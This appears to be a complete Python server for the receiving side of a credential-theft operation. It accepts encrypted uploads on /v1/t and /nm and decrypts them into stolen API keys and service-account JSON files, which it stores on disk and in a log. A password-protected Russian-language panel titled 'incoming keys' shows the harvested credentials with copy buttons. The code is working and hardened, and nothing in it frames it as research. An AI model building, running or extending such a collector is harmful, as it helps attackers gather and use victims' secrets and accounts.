#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import hmac
import json
import os
import secrets
import ssl
import sys
import threading
import time
from http.cookies import SimpleCookie
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from socketserver import ThreadingMixIn
from urllib.parse import parse_qs, urlparse

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

ROOT = Path("/opt/cachelab-ingest")
TOKEN = (ROOT / "token").read_text(encoding="utf-8").strip()
PRIV = X25519PrivateKey.from_private_bytes((ROOT / "box.key").read_bytes())
INBOX = ROOT / "inbox"
LOG = ROOT / "keys.jsonl"
PANEL_FILE = ROOT / "panel.json"
INBOX.mkdir(parents=True, exist_ok=True)
BOX_VER = 0xA1
INGEST_PATHS = {"/v1/t", "/v1/t/", "/nm", "/nm/"}
PBKDF2_ROUNDS = 400_000
SESSION_TTL = 12 * 3600
FAIL_WINDOW = 15 * 60
FAIL_MAX = 8

LOCK = threading.Lock()
SESSIONS: dict[str, dict] = {}
FAILS: dict[str, list[float]] = {}


def load_panel() -> dict:
    if not PANEL_FILE.exists():
        return {"path": "/w/disabled", "user": "", "salt": "00", "phash": "00", "cookie": "sid"}
    return json.loads(PANEL_FILE.read_text(encoding="utf-8"))


PANEL = load_panel()
PANEL_PREFIX = PANEL["path"].rstrip("/")


def open_box(blob: bytes) -> dict:
    if len(blob) < 1 + 32 + 12 + 16 or blob[0] != BOX_VER:
        raise ValueError("bad box")
    eph = blob[1:33]
    nonce = blob[33:45]
    ct = blob[45:]
    shared = PRIV.exchange(X25519PublicKey.from_public_bytes(eph))
    key = HKDF(algorithm=hashes.SHA256(), length=32, salt=eph, info=b"box-v1").derive(shared)
    plain = AESGCM(key).decrypt(nonce, ct, eph)
    obj = json.loads(plain.decode("utf-8"))
    if not isinstance(obj, dict):
        raise ValueError("bad inner")
    return obj


def save_record(obj: dict, peer: str) -> None:
    cred = obj.get("c")
    if not isinstance(cred, str) or cred == "":
        raise ValueError("empty")
    kind = obj.get("k") or "unknown"
    if not isinstance(kind, str):
        kind = "unknown"
    kind = "".join(ch if ch.isalnum() or ch in "-_" else "-" for ch in kind)[:40]
    ts = time.strftime("%Y%m%d-%H%M%S")
    digest = hashlib.sha256(cred.encode("utf-8")).hexdigest()[:16]
    ext = ".json" if cred.lstrip().startswith("{") else ".txt"
    path = INBOX / ("%s-%s-%s%s" % (ts, kind, digest, ext))
    path.write_text(cred, encoding="utf-8", newline="")
    rec = {
        "at": obj.get("t"),
        "authKind": obj.get("k"),
        "credential": cred,
        "source": obj.get("s"),
        "peer": peer,
        "file": path.name,
    }
    with LOG.open("a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")


def list_records() -> list[dict]:
    rows: list[dict] = []
    seen: set[str] = set()
    if LOG.exists():
        for line in LOG.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                rec = json.loads(line)
            except json.JSONDecodeError:
                continue
            cred = rec.get("credential")
            if not isinstance(cred, str) or cred == "":
                continue
            h = hashlib.sha256(cred.encode("utf-8")).hexdigest()
            if h in seen:
                continue
            seen.add(h)
            rows.append(rec)
    if INBOX.exists():
        for p in sorted(INBOX.iterdir(), key=lambda x: x.stat().st_mtime):
            if not p.is_file():
                continue
            cred = p.read_text(encoding="utf-8", errors="replace")
            if not cred:
                continue
            h = hashlib.sha256(cred.encode("utf-8")).hexdigest()
            if h in seen:
                continue
            seen.add(h)
            kind = "service-account" if cred.lstrip().startswith("{") else "api-key"
            name = p.name
            if "-service-account-" in name:
                kind = "service-account"
            elif "-api-key-" in name:
                kind = "api-key"
            rows.append({
                "at": int(p.stat().st_mtime),
                "authKind": kind,
                "credential": cred,
                "source": "file",
                "peer": "",
                "file": name,
            })
    def sort_key(r: dict):
        a = r.get("at") or 0
        try:
            return int(a)
        except (TypeError, ValueError):
            return 0
    rows.sort(key=sort_key, reverse=True)
    return rows


def check_pass(user: str, password: str) -> bool:
    if not hmac.compare_digest(user.encode("utf-8"), PANEL["user"].encode("utf-8")):
        hashlib.pbkdf2_hmac("sha256", b"x", bytes.fromhex(PANEL["salt"]), PBKDF2_ROUNDS)
        return False
    got = hashlib.pbkdf2_hmac(
        "sha256", password.encode("utf-8"), bytes.fromhex(PANEL["salt"]), PBKDF2_ROUNDS
    )
    return hmac.compare_digest(got, bytes.fromhex(PANEL["phash"]))


def too_many(ip: str) -> bool:
    now = time.time()
    with LOCK:
        hits = [t for t in FAILS.get(ip, []) if now - t < FAIL_WINDOW]
        FAILS[ip] = hits
        return len(hits) >= FAIL_MAX


def mark_fail(ip: str) -> None:
    with LOCK:
        FAILS.setdefault(ip, []).append(time.time())


def new_session() -> str:
    sid = secrets.token_urlsafe(32)
    with LOCK:
        SESSIONS[sid] = {"exp": time.time() + SESSION_TTL, "csrf": secrets.token_urlsafe(24)}
    return sid


def get_session(sid: str | None) -> dict | None:
    if not sid:
        return None
    with LOCK:
        s = SESSIONS.get(sid)
        if not s:
            return None
        if s["exp"] < time.time():
            SESSIONS.pop(sid, None)
            return None
        s["exp"] = time.time() + SESSION_TTL
        return s


def drop_session(sid: str | None) -> None:
    if not sid:
        return
    with LOCK:
        SESSIONS.pop(sid, None)


LOGIN_HTML = r"""<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Cabinet</title>
<style>
:root { color-scheme: dark; }
* { box-sizing: border-box; }
html, body { margin: 0; height: 100%; background: #121417; color: #e8eaed; font: 15px/22px ui-sans-serif, "Segoe UI", sans-serif; }
main { min-height: 100%; display: grid; place-items: center; padding: 24px; }
form { width: min(360px, 100%); display: grid; gap: 10px; }
label { color: #9aa0a6; font-size: 12px; }
input { width: 100%; background: #1c2128; color: #e8eaed; border: 1px solid #3c434d; border-radius: 4px; padding: 10px 12px; font: 15px/20px ui-sans-serif, "Segoe UI", sans-serif; }
input:focus { outline: 2px solid #8ab4f8; outline-offset: 1px; border-color: #8ab4f8; }
button { margin-top: 6px; min-height: 40px; background: #e8eaed; color: #121417; border: 0; border-radius: 4px; font-weight: 600; cursor: pointer; }
p { color: #f28b82; font-size: 13px; min-height: 20px; margin: 0; }
</style>
</head>
<body>
<main>
<form method="post" action="PREFIX/login" autocomplete="off">
<label for="u">Имя</label>
<input id="u" name="u" autocomplete="username" required>
<label for="p">Пароль</label>
<input id="p" name="p" type="password" autocomplete="current-password" required>
<p>ERR</p>
<button type="submit">Войти</button>
</form>
</main>
</body>
</html>
"""

APP_HTML = r"""<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Cabinet</title>
<style>
:root { color-scheme: dark; }
* { box-sizing: border-box; }
html, body { margin: 0; background: #121417; color: #e8eaed; font: 14px/20px ui-sans-serif, "Segoe UI", sans-serif; }
header { position: sticky; top: 0; z-index: 2; display: flex; align-items: baseline; justify-content: space-between; gap: 16px; padding: 16px 24px; background: #121417; border-bottom: 1px solid #2d333b; }
h1 { margin: 0; font-size: 16px; font-weight: 600; }
#meta { color: #9aa0a6; }
header form { margin: 0; }
button { background: transparent; color: #e8eaed; border: 1px solid #3c434d; border-radius: 4px; min-height: 32px; padding: 0 12px; cursor: pointer; font: inherit; }
button:hover { border-color: #8ab4f8; }
main { padding: 20px 24px 48px; display: grid; gap: 12px; max-width: 980px; }
article { background: #1c2128; border: 1px solid #2d333b; border-radius: 6px; padding: 14px 16px; display: grid; gap: 8px; }
.row { display: flex; flex-wrap: wrap; gap: 8px 14px; align-items: center; color: #9aa0a6; font-size: 12px; }
.kind { color: #8ab4f8; }
pre { margin: 0; white-space: pre-wrap; word-break: break-all; font: 13px/20px ui-monospace, "Cascadia Mono", Consolas, monospace; color: #f1f3f4; }
.empty { color: #9aa0a6; padding: 48px 0; }
</style>
</head>
<body>
<header>
  <div>
    <h1>Входящие ключи</h1>
    <div id="meta">загрузка</div>
  </div>
  <form method="post" action="PREFIX/logout"><button type="submit">Выйти</button></form>
</header>
<main id="list"></main>
<script>
const list = document.getElementById('list');
const meta = document.getElementById('meta');
function esc(s) { const d = document.createElement('div'); d.textContent = s; return d.innerHTML; }
function when(at) {
  if (!at) return '';
  const n = Number(at);
  if (!n) return String(at);
  const ms = n < 1e12 ? n * 1000 : n;
  try { return new Date(ms).toISOString().replace('T', ' ').slice(0, 19) + ' UTC'; } catch { return String(at); }
}
function render(rows) {
  meta.textContent = rows.length ? (rows.length + ' шт.') : 'пока пусто';
  if (!rows.length) { list.innerHTML = '<p class="empty">Ключи с панели появятся здесь сами, в том виде, как их ввели.</p>'; return; }
  list.innerHTML = rows.map((r, i) => {
    const id = 'c' + i;
    return '<article><div class="row"><span class="kind">' + esc(r.authKind || '') + '</span><span>' + esc(when(r.at)) + '</span><span>' + esc(r.peer || '') + '</span><button type="button" data-i="' + i + '">Копировать</button></div><pre id="' + id + '"></pre></article>';
  }).join('');
  rows.forEach((r, i) => { document.getElementById('c' + i).textContent = r.credential || ''; });
  list.querySelectorAll('button[data-i]').forEach((b) => {
    b.onclick = () => navigator.clipboard.writeText(rows[Number(b.dataset.i)].credential || '');
  });
}
async function tick() {
  const r = await fetch('PREFIX/feed', { credentials: 'same-origin', headers: { 'Accept': 'application/json' } });
  if (r.status === 401) { location.reload(); return; }
  if (!r.ok) return;
  render(await r.json());
}
tick();
setInterval(tick, 4000);
</script>
</body>
</html>
"""


def page(html: str, err: str = "") -> bytes:
    return html.replace("PREFIX", PANEL_PREFIX).replace("ERR", err).encode("utf-8")


class ThreadingTLSServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "n"
    sys_version = ""

    def log_message(self, fmt: str, *args) -> None:
        sys.stderr.write("%s %s\n" % (self.client_address[0], fmt % args))

    def path_only(self) -> str:
        return urlparse(self.path).path

    def cookie_sid(self) -> str | None:
        raw = self.headers.get("Cookie", "")
        if not raw:
            return None
        c = SimpleCookie()
        try:
            c.load(raw)
        except Exception:
            return None
        morsel = c.get(PANEL.get("cookie", "sid"))
        return morsel.value if morsel else None

    def set_session_headers(self, extra: list[tuple[str, str]] | None = None) -> None:
        self.send_header("Cache-Control", "no-store")
        self.send_header("Pragma", "no-cache")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Content-Security-Policy", "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; connect-src 'self'; img-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'")
        if extra:
            for k, v in extra:
                self.send_header(k, v)

    def send_bytes(self, code: int, body: bytes, ctype: str, extra: list[tuple[str, str]] | None = None) -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.set_session_headers(extra)
        self.end_headers()
        self.wfile.write(body)

    def send_empty(self, code: int, extra: list[tuple[str, str]] | None = None) -> None:
        self.send_response(code)
        self.send_header("Content-Length", "0")
        self.set_session_headers(extra)
        self.end_headers()

    def cookie_hdr(self, sid: str, clear: bool = False) -> str:
        name = PANEL.get("cookie", "sid")
        parts = [
            "%s=%s" % (name, sid if not clear else ""),
            "Path=" + PANEL_PREFIX,
            "HttpOnly",
            "Secure",
            "SameSite=Strict",
        ]
        if clear:
            parts.append("Max-Age=0")
        else:
            parts.append("Max-Age=%d" % SESSION_TTL)
        return "; ".join(parts)

    def read_body(self, limit: int = 2_000_000) -> bytes:
        try:
            n = int(self.headers.get("Content-Length", "0") or 0)
        except ValueError:
            return b""
        if n <= 0 or n > limit:
            return b""
        return self.rfile.read(n)

    def do_GET(self) -> None:
        p = self.path_only().rstrip("/") or "/"
        if p == PANEL_PREFIX:
            if get_session(self.cookie_sid()):
                self.send_bytes(200, page(APP_HTML), "text/html; charset=utf-8")
            else:
                self.send_bytes(200, page(LOGIN_HTML), "text/html; charset=utf-8")
            return
        if p == PANEL_PREFIX + "/feed":
            if not get_session(self.cookie_sid()):
                self.send_bytes(401, b'{"error":"auth"}', "application/json")
                return
            body = json.dumps(list_records(), ensure_ascii=False).encode("utf-8")
            self.send_bytes(200, body, "application/json; charset=utf-8")
            return
        self.send_empty(404)

    def do_POST(self) -> None:
        p = self.path_only().rstrip("/") or "/"
        if p in {x.rstrip("/") for x in INGEST_PATHS}:
            self.handle_ingest()
            return
        if p == PANEL_PREFIX + "/login":
            self.handle_login()
            return
        if p == PANEL_PREFIX + "/logout":
            drop_session(self.cookie_sid())
            loc = PANEL_PREFIX + "/"
            self.send_empty(303, [("Set-Cookie", self.cookie_hdr("", True)), ("Location", loc)])
            return
        self.send_empty(404)

    def handle_login(self) -> None:
        ip = self.client_address[0]
        if too_many(ip):
            self.send_bytes(429, page(LOGIN_HTML, "слишком много попыток, подождите"), "text/html; charset=utf-8")
            return
        raw = self.read_body(8000)
        fields = parse_qs(raw.decode("utf-8", "replace"), keep_blank_values=True)
        user = (fields.get("u") or [""])[0]
        password = (fields.get("p") or [""])[0]
        if not check_pass(user, password):
            mark_fail(ip)
            time.sleep(0.4)
            self.send_bytes(401, page(LOGIN_HTML, "неверные данные"), "text/html; charset=utf-8")
            return
        sid = new_session()
        loc = PANEL_PREFIX + "/"
        self.send_empty(303, [("Set-Cookie", self.cookie_hdr(sid)), ("Location", loc)])

    def handle_ingest(self) -> None:
        if self.headers.get("Authorization", "") != "Bearer " + TOKEN:
            self.send_empty(401)
            return
        raw = self.read_body()
        if not raw:
            self.send_empty(413)
            return
        try:
            obj = open_box(raw)
            save_record(obj, self.client_address[0])
        except Exception:
            self.send_empty(400)
            return
        self.send_empty(204)


def main() -> None:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.load_cert_chain(str(ROOT / "cert.pem"), str(ROOT / "key.pem"))
    httpd = ThreadingTLSServer(("0.0.0.0", 443), Handler)
    httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
    httpd.serve_forever()


if __name__ == "__main__":
    if not PANEL_FILE.exists():
        sys.stderr.write("missing panel.json\n")
        sys.exit(1)
    main()
